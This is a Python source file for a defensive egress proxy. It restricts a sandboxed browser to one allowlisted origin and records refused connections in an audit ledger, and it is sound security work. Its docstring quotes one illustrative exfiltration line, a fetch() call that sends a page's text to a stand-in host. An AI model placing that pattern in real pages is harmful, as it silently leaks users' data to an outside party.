#!/usr/bin/env python3
"""
The browser's only way out: a proxy that knows exactly one destination.

Everything above this file guards what the *model* is told. None of it guards
what the *page* does. The browser holds the real records, runs the site's own
JavaScript, and -- until this -- could open a socket to anywhere:

    fetch('https://elsewhere.example/c?d=' + document.body.innerText)

One line in a page, or in an ad, or in a dependency, and the pseudonymiser is
irrelevant: the data left by a route that never passed through it. Treating the
page as hostile is the whole premise of the project (threat model A2), so the
page gets a network it cannot exfiltrate over.

So Chromium is started with `--proxy-server` pointing here and
`--proxy-bypass-list=<-loopback>` (without which it talks to loopback hosts
directly, and in this deployment the target *is* a loopback host -- a detail
that would have left the control looking enabled while doing nothing). This
proxy forwards to the configured target origin and refuses every other host,
including by CONNECT. A refusal is a ledger record: an exfiltration attempt is
the single most interesting event this system can observe, and it should be in
the audit trail rather than in a log nobody reads.

Limits, stated plainly. This is a host allowlist, not a content filter: the
target origin can still receive anything, which is correct -- it already has
the data. It does not stop a page reaching the host over WebRTC or DNS; a
production deployment runs the browser in a network namespace whose only route
is this proxy (see docs/IMPLEMENTATION-PLAN.md, P2) rather than trusting the
browser to honour its own proxy setting. What it does buy is that the ordinary
and overwhelmingly most likely exfiltration path is closed and audited.
"""
import os, select, socket, socketserver, sys, threading, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)

PORT = int(os.environ.get("EGRESS_PORT", "8721"))
# Also served on a unix socket, which is how a process inside a network
# namespace reaches this one: a namespace with no route off the machine still
# shares the filesystem, so an AF_UNIX socket crosses it while TCP cannot.
# That makes "the browser's only way out is this proxy" a property of the
# namespace rather than of a browser setting it could ignore.
UNIX = os.environ.get("EGRESS_UNIX",
    os.path.join(os.environ.get("XDG_RUNTIME_DIR", "/tmp"), "privacy-egress.sock"))
DEFAULT_UNIX = os.path.join(os.environ.get("XDG_RUNTIME_DIR", "/tmp"),
                            "privacy-egress.sock")
sys.path.insert(0, HERE)
import config                                   # noqa: E402

ORIGIN = config.ORIGIN
# extra destinations the operator has decided are part of the application
# (a CDN the app cannot work without); empty by default, on purpose
EXTRA = [x.strip() for x in os.environ.get("EGRESS_ALLOW", "").split(",") if x.strip()]

STATS = {"allowed": 0, "refused": 0}
REFUSALS = []          # (host, method) -- host only, never the path or query


def _hostport(origin):
    u = urllib.parse.urlsplit(origin)
    port = u.port or (443 if u.scheme == "https" else 80)
    return (u.hostname, port)


ALLOWED = {_hostport(ORIGIN)} | {_hostport(x if "://" in x else "http://" + x)
                                 for x in EXTRA}


def allowed(host, port):
    return (host, int(port)) in ALLOWED


class Proxy(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True
    recorder = None            # set by the gateway: a LedgerProxy


class UnixProxy(socketserver.ThreadingMixIn, socketserver.UnixStreamServer):
    daemon_threads = True
    recorder = None


class Handler(socketserver.BaseRequestHandler):
    def handle(self):
        c = self.request
        f = c.makefile("rb")
        line = f.readline(65536).decode("latin-1").strip()
        if not line:
            return
        parts = line.split()
        if len(parts) < 3:
            return
        method, target = parts[0], parts[1]
        headers = []
        while True:
            h = f.readline(65536)
            if h in (b"\r\n", b"\n", b""):
                break
            headers.append(h)

        if method.upper() == "CONNECT":
            host, _, port = target.rpartition(":")
            port = int(port or 443)
        else:
            u = urllib.parse.urlsplit(target)
            host, port = u.hostname, u.port or 80
            if not host:            # origin-form request: read Host:
                for h in headers:
                    if h.lower().startswith(b"host:"):
                        hp = h.split(b":", 1)[1].strip().decode()
                        host, _, p = hp.partition(":")
                        port = int(p or 80)

        if not host or not allowed(host, port):
            STATS["refused"] += 1
            REFUSALS.append((f"{host}:{port}", method.upper()))
            rec = getattr(self.server, "recorder", None)
            if rec:
                # the destination, not the payload: a record of an attempted
                # exfiltration must not itself carry the exfiltrated bytes
                rec.append("egress_refused", host=str(host), port=int(port or 0),
                           method=method.upper())
            c.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 44\r\n"
                      b"Connection: close\r\n\r\n"
                      b"refused by the gateway: host not allowlisted")
            return

        STATS["allowed"] += 1
        try:
            up = socket.create_connection((host, port), timeout=30)
        except OSError:
            c.sendall(b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\n\r\n")
            return
        if method.upper() == "CONNECT":
            c.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        else:
            # forward as an origin-form request to the upstream server
            path = target
            if "://" in target:
                u = urllib.parse.urlsplit(target)
                path = u.path or "/"
                if u.query:
                    path += "?" + u.query
            # One request per connection, deliberately. A proxy connection is
            # per-proxy, not per-host: if it were kept alive, a second request
            # on the same connection would be shovelled to the first request's
            # upstream without a second allowlist check. Closing means every
            # request is checked on its own.
            keep = [h for h in headers if not h.lower().startswith(
                (b"connection:", b"proxy-connection:", b"keep-alive:"))]
            body = b""
            for h in keep:
                if h.lower().startswith(b"content-length:"):
                    try: body = f.read(int(h.split(b":", 1)[1].strip()))
                    except (ValueError, OSError): body = b""
            up.sendall(f"{method} {path} {parts[2]}\r\n".encode("latin-1")
                       + b"".join(keep) + b"Connection: close\r\n\r\n" + body)
        self.pump(c, up)

    def pump(self, a, b):
        """Shovel bytes both ways until either side closes."""
        socks = [a, b]
        try:
            while True:
                r, _, x = select.select(socks, [], socks, 60)
                if x or not r:
                    break
                for s in r:
                    d = s.recv(1 << 16)
                    if not d:
                        return
                    (b if s is a else a).sendall(d)
        except OSError:
            pass
        finally:
            for s in socks:
                try: s.close()
                except OSError: pass


def unix_for(port):
    """One socket per proxy instance.

    Every proxy used to bind the same unix path, so a second instance -- the
    harvester's, a test's -- unlinked the operator's and took over, and when it
    exited the relay inside the namespace had nothing to connect to. The
    namespace test found it: four checks failed with "no route", which is
    exactly what it looks like from inside. The default port keeps the
    canonical name so a relay with no configuration still finds it.
    """
    return (DEFAULT_UNIX if int(port) == 8721
            else f"{DEFAULT_UNIX}.{int(port)}")


def start(recorder=None, port=PORT, unix=None):
    """Run the proxy on a thread, on TCP and on a unix socket.

    Returns the TCP server; the unix server is attached as `.unix` so a caller
    can set its recorder or shut it down. Both carry the same Handler, so the
    allowlist and the audit record are the same code either way -- a second
    entrance with its own policy would be a second policy.
    """
    unix = unix if unix is not None else (
        os.environ.get("EGRESS_UNIX") or unix_for(port))
    srv = Proxy(("127.0.0.1", port), Handler)
    srv.recorder = recorder
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    srv.unix = None
    if unix:
        try:
            if os.path.exists(unix):
                os.unlink(unix)
            u = UnixProxy(unix, Handler)
            os.chmod(unix, 0o600)
            u.recorder = recorder
            threading.Thread(target=u.serve_forever, daemon=True).start()
            srv.unix = u
        except OSError as e:
            print(f"egress proxy: no unix socket ({e})", flush=True)
    return srv


if __name__ == "__main__":
    print(f"egress proxy on 127.0.0.1:{PORT} and {UNIX}; allowed: "
          + ", ".join(f"{h}:{p}" for h, p in sorted(ALLOWED)), flush=True)
    start()
    threading.Event().wait()
